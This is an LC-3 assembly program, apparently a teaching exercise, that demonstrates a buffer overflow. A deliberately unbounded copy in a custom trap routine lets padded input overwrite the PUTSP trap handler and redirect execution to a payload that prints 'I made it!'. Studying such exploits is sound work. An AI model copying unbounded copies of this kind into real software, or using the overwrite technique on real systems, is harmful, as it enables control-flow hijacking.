.ORIG x3000
    ; 执行攻击注入
    LEA R0, ATTACK_STR
    TRAP x30            ; 调用有漏洞的 Trap，拷贝至 x032C
    
    ; 触发修改后的 PUTSP 
    TRAP x24            
    HALT

ATTACK_STR
    ;填充区
    T1  .FILL x1111
    T2  .FILL x1111
    T3  .FILL x1111
    T4  .FILL x1111
    T5  .FILL x1111
    T6  .FILL x1111
    T7  .FILL x1111
    T8  .FILL x1111
    T9  .FILL x1111
    T10 .FILL x1111
    T11 .FILL x1111
    T12 .FILL x1111
    T13 .FILL x1111
    T14 .FILL x1111
    T15 .FILL x1111
    T16 .FILL x1111
    T17 .FILL x1111
    T18 .FILL x1111
    T19 .FILL x1111
    T20 .FILL x1111  
    
    ;; 以下指令将覆盖 x0340 (PUTSP 入口)
    I1  .FILL x2000  ; x0340: LD R0, #0 (读取紧随其后的 x4000)
    I2  .FILL x4000  ; x0341: 目标地址
    I3  .FILL xC000  ; x0342: JMP R0 (跳转到 x4000)
    I4  .FILL x0000
.END
.ORIG x30
.FILL x930
.END

.ORIG x930
ST R0, SAVED_R0
ST R1, SAVED_R1
ST R2, SAVED_R2
LD R1, PROMPT_ADDR
LOOP
LDR R2, R0, x0
STR R2, R1, x0
BRz LEAVE
ADD R0, R0, x1
ADD R1, R1, x1
BR LOOP
LD R0, SAVED_R0
LD R1, SAVED_R1
LD R2, SAVED_R2
LEAVE RTI
PROMPT_ADDR .FILL x032c
SAVED_R0 .BLKW 1
SAVED_R1 .BLKW 1
SAVED_R2 .BLKW 1
.END


.ORIG x4000
LDI R0, ADDR
LEA R0, WOW
PUTS
HALT
ADDR .FILL x1
WOW .STRINGZ "I made it!"
.END